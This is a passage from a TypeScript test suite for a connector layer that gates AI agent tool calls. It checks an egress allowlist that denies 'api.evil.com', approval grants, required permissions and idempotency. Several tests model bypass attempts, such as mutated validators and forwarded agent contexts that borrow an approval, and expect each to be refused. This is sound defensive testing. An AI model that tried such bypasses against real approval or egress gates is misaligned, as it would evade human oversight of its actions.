    const schema = Object.assign(() => undefined, {
      '~standard': {
        version: 1 as const,
        vendor: 'breakwater-callable-test',
        validate: (value: unknown) => ({ value: String(value) }),
        jsonSchema: {
          input: () => ({ type: 'string' }),
          output: () => ({ type: 'string' }),
        },
      },
    }) as unknown as PublicSchema<string>;
    const execute = vi.fn(async (value: string) => value);
    const tool = createConnector<string, string>({
      id: 'direct.mutated-callable-validator',
      description: 'Reject a callable schema validator mutation',
      inputSchema: schema,
      execute,
      permissions: { sideEffect: 'read' },
    });
    (
      tool.inputSchema as unknown as {
        '~standard': { validate: (value: unknown) => { value: unknown } };
      }
    )['~standard'].validate = () => ({ value: 'bypassed' });

    await expect(invokeConnector(tool, 'untrusted')).rejects.toThrow(
      'invokeConnector refuses a connector whose execution boundary was modified after construction',
    );
    expect(execute).not.toHaveBeenCalled();
  });

  it('contains throwing accessors on a modified execution boundary', async () => {
    const accessorSecret = 'private-execute-accessor-6d59ef';
    const execute = vi.fn(async () => ({ ok: true }));
    const tool = createConnector<unknown, { ok: boolean }>({
      id: 'direct.throwing-execute-accessor',
      description: 'Contain an execute accessor installed after construction',
      execute,
      permissions: { sideEffect: 'read' },
    });
    Object.defineProperty(tool, 'execute', {
      configurable: true,
      get() {
        throw new Error(accessorSecret);
      },
    });

    const failure = await invokeConnector(tool, {}).catch(
      (error: unknown) => error,
    );
    expect(failure).toBeInstanceOf(TypeError);
    expect(failure).toMatchObject({
      message:
        'invokeConnector refuses a connector whose execution boundary was modified after construction',
    });
    expect(exposedErrorText(failure)).not.toContain(accessorSecret);
    expect(execute).not.toHaveBeenCalled();
  });

  it('wraps evaluator throws and preserves application error identity', async () => {
    const policyError = new ConnectorPolicyError(
      'direct.policy-error',
      'custom-policy',
      'application-owned denial',
    );
    const policyTool = createConnector<unknown, unknown>({
      id: 'direct.policy-error',
      description: 'Throw an application-owned connector policy error',
      execute: async () => ({}),
      permissions: { sideEffect: 'read' },
      policies: {
        evaluators: [
          {
            name: 'custom-policy',
            evaluate: async () => {
              throw policyError;
            },
          },
        ],
      },
    });
    await expect(invokeConnector(policyTool, {})).rejects.toMatchObject({
      code: 'EVALUATOR_FAILED',
      cause: policyError,
    });

    const applicationError = new Error('application-owned failure');
    const applicationTool = createConnector<unknown, unknown>({
      id: 'direct.application-error',
      description: 'Throw an application error',
      execute: async () => {
        throw applicationError;
      },
      permissions: { sideEffect: 'read' },
    });
    await expect(invokeConnector(applicationTool, {})).rejects.toBe(
      applicationError,
    );
  });

  const unreadableConnectorId = 'direct.unreadable-connector';
  it.each([
    {
      label:
        'the connector policy error when its connector property cannot be read',
      id: unreadableConnectorId,
      description:
        'Throw a policy error whose connector property cannot be read',
      hostile: new Proxy(
        new ConnectorPolicyError(
          unreadableConnectorId,
          'custom-policy',
          'application-owned denial',
        ),
        {
          get(target, key, receiver) {
            if (key === 'connector') throw new Error('trap');
            return Reflect.get(target, key, receiver);
          },
        },
      ),
    },
    {
      label: 'the connector value when its prototype chain cannot be read',
      id: 'direct.unreadable-prototype',
      description: 'Throw a value whose prototype chain cannot be read',
      hostile: new Proxy(
        { marker: 'unreadable-prototype' },
        {
          getPrototypeOf(): never {
            throw new Error('prototype unreadable');
          },
        },
      ),
    },
  ])('rejects with $label', async ({ id, description, hostile }) => {
    // #given
    const audit = new AuditLogger();
    const tool = createConnector<unknown, unknown>({
      id,
      description,
      execute: async () => {
        throw hostile;
      },
      permissions: { sideEffect: 'read' },
      policies: { audit },
    });
    // #when
    const failure = await invokeConnector(tool, {}).catch(
      (error: unknown) => error,
    );
    // #then
    expect(failure).toBe(hostile);
    expect(audit.events()).toEqual([
      expect.objectContaining({
        decision: 'error',
        decisionCode: 'CONNECTOR_EXECUTION_FAILED',
        detail: expect.objectContaining({ stage: 'execute' }),
      }),
    ]);
  });
});

describe('network egress gate', () => {
  it('denies execution when a declared domain is not allowlisted', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'read', egress: ['api.evil.com'] },
      policies: {
        networkEgress: { allowedDomains: ['api.salesforce.com'] },
        audit,
      },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('network-egress');
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        action: 'connector.execute',
        resource: 'salesforce.createContact',
        decision: 'denied',
        detail: { policy: 'network-egress', sideEffect: 'read' },
      },
    ]);
  });

  it('runs when every declared domain is allowlisted', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: {
        sideEffect: 'read',
        egress: ['api.salesforce.com', 'login.salesforce.com'],
      },
      policies: {
        networkEgress: {
          allowedDomains: ['*.salesforce.com'],
        },
      },
    });
    // #when / #then
    expect(await run(tool, input)).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('does not gate egress when no networkEgress policy is bound', async () => {
    // #given
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', egress: ['api.anywhere.com'] },
    });
    // #when / #then
    expect(await run(tool, input)).toEqual({ ok: true });
  });
});

describe('custom tool-boundary evaluators', () => {
  it('denies when a custom evaluator rejects the call', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      policies: {
        audit,
        evaluators: [
          {
            name: 'quiet-hours',
            evaluate: () => ({ allowed: false, reason: 'outside 9-5' }),
          },
        ],
      },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('quiet-hours');
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', detail: { policy: 'quiet-hours' } },
    ]);
  });

  it('runs custom evaluators after the built-in egress gate in order', async () => {
    // #given
    const order: string[] = [];
    const evaluator = (name: string) => ({
      name,
      evaluate: () => {
        order.push(name);
        return { allowed: true as const };
      },
    });
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', egress: ['api.salesforce.com'] },
      policies: {
        networkEgress: { allowedDomains: ['api.salesforce.com'] },
        evaluators: [evaluator('custom-1'), evaluator('custom-2')],
      },
    });
    // #when
    await run(tool, input);
    // #then
    expect(order).toEqual(['custom-1', 'custom-2']);
  });

  it('denies via egress before custom evaluators run', async () => {
    // #given
    const custom = vi.fn(() => ({ allowed: true as const }));
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', egress: ['api.evil.com'] },
      policies: {
        networkEgress: { allowedDomains: ['api.salesforce.com'] },
        evaluators: [{ name: 'custom', evaluate: custom }],
      },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect((failure as ConnectorPolicyError).policy).toBe('network-egress');
    expect(custom).not.toHaveBeenCalled();
  });

  it('passes the tool-call context to custom evaluators', async () => {
    // #given
    let seen: unknown;
    const { tool } = makeConnector({
      permissions: { sideEffect: 'write', egress: ['api.salesforce.com'] },
      policies: {
        evaluators: [
          {
            name: 'capture',
            evaluate: (context) => {
              seen = context;
              return { allowed: true };
            },
          },
        ],
      },
    });
    // #when
    await run(tool, input);
    // #then
    expect(seen).toMatchObject({
      connectorId: 'salesforce.createContact',
      sideEffect: 'write',
      egress: ['api.salesforce.com'],
      input: { email: 'ada@example.com' },
    });
  });

  it('enforces crossWorkflowIsolation end-to-end through policies.evaluators', async () => {
    // #given — the caller's scope is runtime-minted into requestContext
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      inputSchema: z.object({ workflowId: z.string().optional() }),
      permissions: { sideEffect: 'read' },
      policies: {
        audit,
        evaluators: [
          crossWorkflowIsolation({
            targetScopeOf: (call) =>
              (call.input as { workflowId?: string }).workflowId,
          }),
        ],
      },
    });
    const context = makeContext();
    context.requestContext?.set(WORKFLOW_SCOPE_CONTEXT_KEY, 'wf-a');

    // #when — a call addressing ANOTHER workflow's state
    const failure = await run(tool, { workflowId: 'wf-b' }, context).catch(
      (error: unknown) => error,
    );

    // #then — denied via the standard evaluator gate, audited
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe(
      'cross-workflow-isolation',
    );
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', detail: { policy: 'cross-workflow-isolation' } },
    ]);

    // #then — the same call scoped to its own workflow executes
    expect(await run(tool, { workflowId: 'wf-a' }, context)).toEqual({
      ok: true,
    });
  });

  it('fails closed when a custom evaluator crashes', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      policies: {
        audit,
        evaluators: [
          {
            name: 'flaky',
            evaluate: () => {
              throw new Error(PRIVATE_BACKEND_SENTINEL);
            },
          },
        ],
      },
    });
    // #when / #then
    await expect(run(tool, input)).rejects.toMatchObject({
      cause: expect.objectContaining({ message: PRIVATE_BACKEND_SENTINEL }),
    });
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'error',
        reason: 'flaky evaluator failed',
        detail: { policy: 'flaky' },
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });
});

describe('write permission gate', () => {
  it('denies a destructive call with no grant outside an agent run', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'destructive' },
      policies: { audit },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('write-permissions');
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { decision: 'denied', detail: { policy: 'write-permissions' } },
    ]);
  });

  it('runs a destructive call when the request carries a grant', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    const context = makeContext({
      approved: ['salesforce.createContact'],
    });
    // #when / #then
    expect(await run(tool, input, context)).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it.each([
    ['connector', { connectorId: 'salesforce.otherCall' }],
    ['workflow', { grantWorkflowId: 'workflow-2' }],
    ['run', { grantRunId: 'tenant_run-2' }],
    ['tenant', { grantIsolationScope: 'other-tenant' }],
    ['step', { grantStepPath: ['other-gate'] }],
    ['suspension', { grantSuspendedAt: 999 }],
    ['resume count', { grantResumeCount: 1 }],
    ['tool call', { grantToolCallId: 'call-2' }],
  ] as const)('denies a tool-call grant with the wrong %s identity', async (_field, options) => {
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });

    await expect(
      run(tool, input, makeToolCallGrantContext(options)),
    ).rejects.toThrow(ConnectorPolicyError);
    expect(execute).not.toHaveBeenCalled();
  });

  it('fails closed for legacy connector arrays and malformed structured grants', async () => {
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    const legacyOnly = makeToolCallGrantContext({
      grants: ['salesforce.createContact'],
    });
    const mixed = makeToolCallGrantContext({
      grants: [
        {
          scope: 'tool-call',
          connectorId: 'salesforce.createContact',
          workflowId: 'workflow-1',
          runId: 'tenant_run-1',
          isolationScope: 'tenant',
          suspension: {
            stepPath: ['gate'],
            suspendedAt: 1_000,
            resumeCount: 2,
          },
          toolCallId: 'call-1',
        },
        { connectorId: 'malformed' },
      ],
    });
    const legacyAlongsideStructured = makeToolCallGrantContext({
      legacyGrant: ['salesforce.createContact'],
    });

    for (const context of [legacyOnly, mixed, legacyAlongsideStructured]) {
      await expect(run(tool, input, context)).rejects.toThrow(
        ConnectorPolicyError,
      );
    }
    expect(execute).not.toHaveBeenCalled();
  });

  it('keeps retry authority on the same toolCallId but denies a new call identity', async () => {
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    const approvedAttempt = makeToolCallGrantContext();

    expect(await run(tool, input, approvedAttempt)).toEqual({ ok: true });
    expect(await run(tool, input, approvedAttempt)).toEqual({ ok: true });
    await expect(
      run(
        tool,
        input,
        makeToolCallGrantContext({ agentToolCallId: 'call-retried-by-model' }),
      ),
    ).rejects.toThrow(ConnectorPolicyError);
    expect(execute).toHaveBeenCalledTimes(2);
  });

  it('authorizes an explicit run-scoped grant independently of suspension grants', async () => {
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    const requestContext = new RequestContext();
    requestContext.set(WORKFLOW_SCOPE_CONTEXT_KEY, 'workflow-1');
    requestContext.set('runId', 'tenant_run-1');
    requestContext.set(ISOLATION_SCOPE_CONTEXT_KEY, 'tenant');
    requestContext.set(CONNECTOR_EXECUTION_CONTEXT_KEY, {
      kind: 'start',
      workflowId: 'workflow-1',
      runId: 'tenant_run-1',
      isolationScope: 'tenant',
    });
    requestContext.set(CONNECTOR_GRANTS_CONTEXT_KEY, [
      {
        scope: 'run',
        connectorId: 'salesforce.createContact',
        workflowId: 'workflow-1',
        runId: 'tenant_run-1',
        isolationScope: 'tenant',
      },
    ]);

    expect(
      await run(tool, input, {
        requestContext,
      } as unknown as ToolExecutionContext),
    ).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('audits effective grant scope and identity without connector input', async () => {
    const audit = new AuditLogger();
    const { tool } = makeConnector({
      permissions: { sideEffect: 'destructive' },
      policies: { audit },
    });
    const privateInput = { email: PRIVATE_BACKEND_SENTINEL };

    await run(tool, privateInput, makeToolCallGrantContext());

    expect(audit.events()).toContainEqual(
      expect.objectContaining({
        action: 'connector.approval',
        resource: 'salesforce.createContact',
        decision: 'allowed',
        detail: expect.objectContaining({
          grantScope: 'tool-call',
          workflowId: 'workflow-1',
          runId: 'tenant_run-1',
          stepPath: ['gate'],
          suspendedAt: 1_000,
          resumeCount: 2,
          toolCallId: 'call-1',
        }),
      }),
    );
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_BACKEND_SENTINEL,
    );
  });

  it('ignores grants for other connectors', async () => {
    // #given
    const { tool } = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    const context = makeContext({ approved: ['salesforce.somethingElse'] });
    // #when
    const failure = await run(tool, input, context).catch(
      (error: unknown) => error,
    );
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('write-permissions');
  });

  it('requires a grant even under an agent-run context', async () => {
    // #given — an agent-shaped context is forwardable into nested and
    // direct calls, so it is no proof that Mastra's native approval ran for
    // THIS call
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    // #when / #then
    await expect(
      run(tool, input, makeContext({ agent: true })),
    ).rejects.toThrow(ConnectorPolicyError);
    expect(execute).not.toHaveBeenCalled();
    expect(
      await run(
        tool,
        input,
        makeContext({ agent: true, approved: ['salesforce.createContact'] }),
      ),
    ).toEqual({ ok: true });
  });

  it('does not let a forwarded agent context bypass the grant', async () => {
    // #given — a composite tool forwards the agent context it received into
    // a nested destructive connector; Mastra's approval loop only ever saw
    // the OUTER tool call, so the inner call must still require a grant
    const inner = makeConnector({
      permissions: { sideEffect: 'destructive' },
    });
    const composite = createConnector({
      id: 'crm.cleanupPipeline',
      description: 'Composite cleanup calling a nested connector',
      execute: async (_input, context) => run(inner.tool, input, context),
      permissions: { sideEffect: 'read' },
    });
    // #when — the outer tool's valid grant is forwarded too. It must not become
    // a wildcard for the inner connector even though the tool-call identity
    // and exact suspension leg are otherwise unchanged.
    const denied = await run(
      composite,
      input,
      makeContext({
        agent: true,
        approved: ['crm.cleanupPipeline'],
      }),
    ).catch((error: unknown) => error);
    // #then
    expect(denied).toBeInstanceOf(ConnectorPolicyError);
    expect((denied as ConnectorPolicyError).connector).toBe(
      'salesforce.createContact',
    );
    expect((denied as ConnectorPolicyError).policy).toBe('write-permissions');
    expect(inner.execute).not.toHaveBeenCalled();
  });

  it('gates writes matched by the org glob policy', async () => {
    // #given
    const { tool } = makeConnector({
      policies: { writePermissions: { requireApproval: ['salesforce.*'] } },
    });
    // #when / #then
    await expect(run(tool, input)).rejects.toThrow(ConnectorPolicyError);
    expect(
      await run(
        tool,
        input,
        makeContext({ approved: ['salesforce.createContact'] }),
      ),
    ).toEqual({ ok: true });
  });

  it('leaves unmatched writes ungated', async () => {
    // #given
    const { tool } = makeConnector({
      policies: { writePermissions: { requireApproval: ['github.*'] } },
    });
    // #when / #then
    expect(await run(tool, input)).toEqual({ ok: true });
  });

  it('honors the destructive opt-out', async () => {
    // #given
    const { tool } = makeConnector({
      permissions: { sideEffect: 'destructive' },
      policies: {
        writePermissions: { destructiveRequiresApproval: false },
      },
    });
    // #when / #then
    expect(await run(tool, input)).toEqual({ ok: true });
  });
});

describe('required-permissions gate', () => {
  const REQUIRED = ['contacts.write', 'crm.access'] as const;
  const PRIVATE_EFFECTIVE_SENTINEL = 'privatebackend.effectiveonly';

  function permissionConnector(
    overrides: Partial<Parameters<typeof createConnector>[0]> = {},
  ) {
    return makeConnector({
      permissions: { sideEffect: 'read', requiredPermissions: REQUIRED },
      ...overrides,
    });
  }

  it.each([
    ['a non-array', 'contacts.write'],
    ['an empty list', []],
    ['a duplicate identifier', ['contacts.write', 'contacts.write']],
    ['a malformed identifier', ['Contacts.write']],
    ['a non-string entry', ['contacts.write', 42]],
  ])('rejects a manifest declaring %s at construction', (_label, requiredPermissions) => {
    expect(() =>
      makeConnector({
        permissions: {
          sideEffect: 'read',
          requiredPermissions:
            requiredPermissions as unknown as readonly string[],
        },
      }),
    ).toThrow(/permissions\.requiredPermissions/);
  });

  it('exposes the frozen requiredPermissions via connectorManifest()', () => {
    const { tool } = permissionConnector();
    const manifest = connectorManifest(tool);
    expect(manifest?.requiredPermissions).toEqual([...REQUIRED]);
    expect(Object.isFrozen(manifest?.requiredPermissions)).toBe(true);
  });

  it('runs when the projection holds every required permission, tolerating duplicates and extras', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = permissionConnector({ policies: { audit } });
    const context = makeContext({
      principalPermissions: {
        permissions: [
          'contacts.write',
          'contacts.write',
          'crm.access',
          'unrelated.extra',
        ],
        policyVersion: 'permissions-v7',
      },
    });
    // #when / #then
    expect(await run(tool, input, context)).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
    expect(audit.events()).toMatchObject([
      {
        action: 'connector.authorize',
        decision: 'allowed',
        detail: {
          policy: 'required-permissions',
          requiredPermissions: [...REQUIRED],
          permissionPolicyVersion: 'permissions-v7',
        },
      },
      { action: 'connector.execute', decision: 'allowed' },
    ]);
  });

  it('denies when any one required permission is absent and audits the policy snapshot without effective-authority leakage', async () => {
    // #given — the projection holds one required permission plus a private
    // effective-only identifier that must never appear in audit
    const audit = new AuditLogger();
    const { tool, execute } = permissionConnector({ policies: { audit } });
    const context = makeContext({
      principalPermissions: {
        permissions: ['contacts.write', PRIVATE_EFFECTIVE_SENTINEL],
        policyVersion: 'permissions-v8',
      },
    });
    // #when
    const failure = await run(tool, input, context).catch(
      (error: unknown) => error,
    );
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe(
      'required-permissions',
    );
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'denied',
        detail: {
          policy: 'required-permissions',
          requiredPermissions: [...REQUIRED],
          permissionPolicyVersion: 'permissions-v8',
        },
      },
    ]);
    expect(JSON.stringify(audit.events())).not.toContain(
      PRIVATE_EFFECTIVE_SENTINEL,
    );
    expect((failure as ConnectorPolicyError).message).not.toContain(
      PRIVATE_EFFECTIVE_SENTINEL,
    );
  });

  it.each([
    ['no projection at all', undefined],
    ['a null projection (explicit host retirement)', null],
    ['a non-object projection', 'contacts.write'],
    ['an array projection', ['contacts.write']],
    [
      'a non-array permission set',
      { permissions: 'contacts.write', policyVersion: 'v1' },
    ],
    [
      'a malformed permission identifier',
      { permissions: ['Contacts.write'], policyVersion: 'v1' },
    ],
    [
      'a non-string permission entry',
      { permissions: ['contacts.write', 42], policyVersion: 'v1' },
    ],
    [
      'a blank policy version',
      { permissions: [...REQUIRED], policyVersion: '   ' },
    ],
    [
      'a control-character policy version',
      { permissions: [...REQUIRED], policyVersion: '\n' },
    ],
    [
      'a policy version over the length bound',
      { permissions: [...REQUIRED], policyVersion: 'v'.repeat(201) },
    ],
    ['a missing policy version', { permissions: [...REQUIRED] }],
  ])('fails closed for %s', async (_label, principalPermissions) => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = permissionConnector({ policies: { audit } });
    // #when
    const failure = await run(
      tool,
      input,
      makeContext({ principalPermissions }),
    ).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe(
      'required-permissions',
    );
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      {
        decision: 'denied',
        detail: {
          policy: 'required-permissions',
          requiredPermissions: [...REQUIRED],
          permissionPolicyVersion: null,
        },
      },
    ]);
  });

  it('ignores the projection entirely on a connector that declares no required permissions', async () => {
    // #given — garbage under the key must not affect an undeclared manifest
    const { tool, execute } = makeConnector();
    const context = makeContext({
      principalPermissions: { permissions: 'garbage', policyVersion: 42 },
    });
    // #when / #then
    expect(await run(tool, input, context)).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('a nested connector call cannot broaden authority: the inner requirement is checked against the same projection', async () => {
    // #given — the outer connector is authorized; the nested one requires a
    // permission the projection does not hold
    const inner = makeConnector({
      id: 'payments.release',
      permissions: {
        sideEffect: 'read',
        requiredPermissions: ['payments.release'],
      },
    });
    const composite = createConnector({
      id: 'crm.settleAccount',
      description: 'Composite settlement calling a nested connector',
      execute: async (_input, executionContext) =>
        run(inner.tool, input, executionContext),
      permissions: {
        sideEffect: 'read',
        requiredPermissions: ['contacts.write'],
      },
    });
    const context = makeContext({
      principalPermissions: {
        permissions: ['contacts.write'],
        policyVersion: 'permissions-v9',
      },
    });
    // #when
    const denied = await run(composite, input, context).catch(
      (error: unknown) => error,
    );
    // #then
    expect(denied).toBeInstanceOf(ConnectorPolicyError);
    expect((denied as ConnectorPolicyError).connector).toBe('payments.release');
    expect((denied as ConnectorPolicyError).policy).toBe(
      'required-permissions',
    );
    expect(inner.execute).not.toHaveBeenCalled();
  });

  it('denies an unauthorized dry-run request: a simulation still needs an authorized principal', async () => {
    // #given
    const dryRunExecute = vi.fn(async () => ({ ok: true, simulated: true }));
    const { tool, execute } = permissionConnector({
      permissions: {
        sideEffect: 'write',
        requiredPermissions: REQUIRED,
        dryRun: true,
      },
      dryRunExecute,
    });
    // #when
    const failure = await run(tool, input, makeContext({ dryRun: true })).catch(
      (error: unknown) => error,
    );
    // #then — denied by authorization, not by the dry-run branch
    expect((failure as ConnectorPolicyError).policy).toBe(
      'required-permissions',
    );
    expect(dryRunExecute).not.toHaveBeenCalled();
    expect(execute).not.toHaveBeenCalled();
  });

  it('an authorized dry-run still simulates without an approval grant', async () => {
    // #given
    const dryRunExecute = vi.fn(async () => ({ ok: true, simulated: true }));
    const { tool, execute } = permissionConnector({
      permissions: {
        sideEffect: 'write',
        requiredPermissions: REQUIRED,
        requiresApproval: true,
        dryRun: true,
      },
      dryRunExecute,
    });
    const context = makeContext({
      dryRun: true,
      principalPermissions: {
        permissions: [...REQUIRED],
        policyVersion: 'permissions-v10',
      },
    });
    // #when / #then
    expect(await run(tool, input, context)).toEqual({
      ok: true,
      simulated: true,
    });
    expect(dryRunExecute).toHaveBeenCalledTimes(1);
    expect(execute).not.toHaveBeenCalled();
  });

  it('a valid approval grant does not elevate an unauthorized principal', async () => {
    // #given — the write gate WOULD pass (exact structured grant), but the
    // principal is not authorized to invoke this connector at all
    const audit = new AuditLogger();
    const { tool, execute } = permissionConnector({
      permissions: {
        sideEffect: 'destructive',
        requiredPermissions: REQUIRED,
      },
      policies: { audit },
    });
    const context = makeContext({
      approved: ['salesforce.createContact'],
      principalPermissions: {
        permissions: ['contacts.write'],
        policyVersion: 'permissions-v11',
      },
    });
    // #when
    const failure = await run(tool, input, context).catch(
      (error: unknown) => error,
    );
    // #then — denied by authorization BEFORE the grant is even consulted
    expect((failure as ConnectorPolicyError).policy).toBe(
      'required-permissions',
    );
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events().map((event) => event.action)).not.toContain(
      'connector.approval',
    );
  });

  it('a satisfied permission gate does not replace the approval grant', async () => {
    // #given — authorization passes, approval is still missing
    const audit = new AuditLogger();
    const { tool, execute } = permissionConnector({
      permissions: {
        sideEffect: 'destructive',
        requiredPermissions: REQUIRED,
      },
      policies: { audit },
    });
    const context = makeContext({
      principalPermissions: {
        permissions: [...REQUIRED],
        policyVersion: 'permissions-v12',
      },
    });
    // #when
    const failure = await run(tool, input, context).catch(
      (error: unknown) => error,
    );
    // #then — the authorize event fired, then the write gate denied
    expect((failure as ConnectorPolicyError).policy).toBe('write-permissions');
    expect(execute).not.toHaveBeenCalled();
    expect(audit.events()).toMatchObject([
      { action: 'connector.authorize', decision: 'allowed' },
      { decision: 'denied', detail: { policy: 'write-permissions' } },
    ]);
  });
});

describe('gate ordering', () => {
  it('denies via egress before the approval gate', async () => {
    // #given — both gates would deny; egress must fire first
    const audit = new AuditLogger();
    const { tool } = makeConnector({
      permissions: { sideEffect: 'destructive', egress: ['api.evil.com'] },
      policies: {
        networkEgress: { allowedDomains: ['api.salesforce.com'] },
        audit,
      },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect((failure as ConnectorPolicyError).policy).toBe('network-egress');
    expect(audit.events()).toHaveLength(1);
  });

  it('denies via approval before reading the idempotency store', async () => {
    // #given
    const get = vi.fn(() => undefined);
    const { tool } = makeConnector({
      permissions: { sideEffect: 'destructive', idempotencyKey: true },
      policies: { idempotencyStore: { get, put: () => {} } },
    });
    // #when
    const failure = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    ).catch((error: unknown) => error);
    // #then
    expect((failure as ConnectorPolicyError).policy).toBe('write-permissions');
    expect(get).not.toHaveBeenCalled();
  });

  it('denies via egress before the required-permissions gate', async () => {
    // #given — both gates would deny; the evaluator loop must fire first
    const audit = new AuditLogger();
    const { tool } = makeConnector({
      permissions: {
        sideEffect: 'read',
        egress: ['api.evil.com'],
        requiredPermissions: ['contacts.write'],
      },
      policies: {
        networkEgress: { allowedDomains: ['api.salesforce.com'] },
        audit,
      },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect((failure as ConnectorPolicyError).policy).toBe('network-egress');
    expect(audit.events()).toHaveLength(1);
  });

  it('denies via required-permissions before reading the idempotency store or consuming rate budget', async () => {
    // #given — an unauthorized keyed call: no store read, no budget spend
    const get = vi.fn(() => undefined);
    const increment = vi.fn(() => 1);
    const { tool } = makeConnector({
      permissions: {
        sideEffect: 'write',
        requiredPermissions: ['contacts.write'],
        idempotencyKey: true,
        rateLimit: '100/min',
      },
      policies: {
        idempotencyStore: { get, put: () => {} },
        rateLimitStore: { increment },
      },
    });
    // #when
    const failure = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    ).catch((error: unknown) => error);
    // #then
    expect((failure as ConnectorPolicyError).policy).toBe(
      'required-permissions',
    );
    expect(get).not.toHaveBeenCalled();
    expect(increment).not.toHaveBeenCalled();
  });
});

describe('idempotency', () => {
  it('requires a bound store at definition time', () => {
    // #when / #then
    expect(() =>
      makeConnector({
        permissions: { sideEffect: 'write', idempotencyKey: true },
      }),
    ).toThrow(TypeError);
  });

  it('denies calls that omit the idempotency key', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });
    // #when
    const failure = await run(tool, input).catch((error: unknown) => error);
    // #then
    expect(failure).toBeInstanceOf(ConnectorPolicyError);
    expect((failure as ConnectorPolicyError).policy).toBe('idempotency');
    expect(execute).not.toHaveBeenCalled();
  });

  it('replays the stored result instead of re-executing', async () => {
    // #given
    const audit = new AuditLogger();
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore(), audit },
    });
    // #when
    const first = await run(tool, input, makeContext({ idempotencyKey: 'k1' }));
    const second = await run(
      tool,
      input,
      makeContext({ idempotencyKey: 'k1' }),
    );
    // #then
    expect(execute).toHaveBeenCalledTimes(1);
    expect(second).toEqual(first);
    expect(audit.events()).toMatchObject([
      { decision: 'allowed', detail: { idempotencyKey: 'k1' } },
      { decision: 'allowed', detail: { replayed: true, idempotencyKey: 'k1' } },
    ]);
  });

  it('replays stored undefined results', async () => {
    // #given
    const execute = vi.fn(async (): Promise<undefined> => undefined);
    const tool = createConnector({
      id: 'mailer.send',
      description: 'Send mail',
      execute,
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });
    // #when
    await run(tool, {}, makeContext({ idempotencyKey: 'k1' }));
    // #then
    expect(
      await run(tool, {}, makeContext({ idempotencyKey: 'k1' })),
    ).toBeUndefined();
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('executes again under a different key', async () => {
    // #given
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'write', idempotencyKey: true },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    });
    // #when
    await run(tool, input, makeContext({ idempotencyKey: 'k1' }));
    await run(tool, input, makeContext({ idempotencyKey: 'k2' }));
    // #then
    expect(execute).toHaveBeenCalledTimes(2);
  });

  it('replays through a Promise-returning store', async () => {
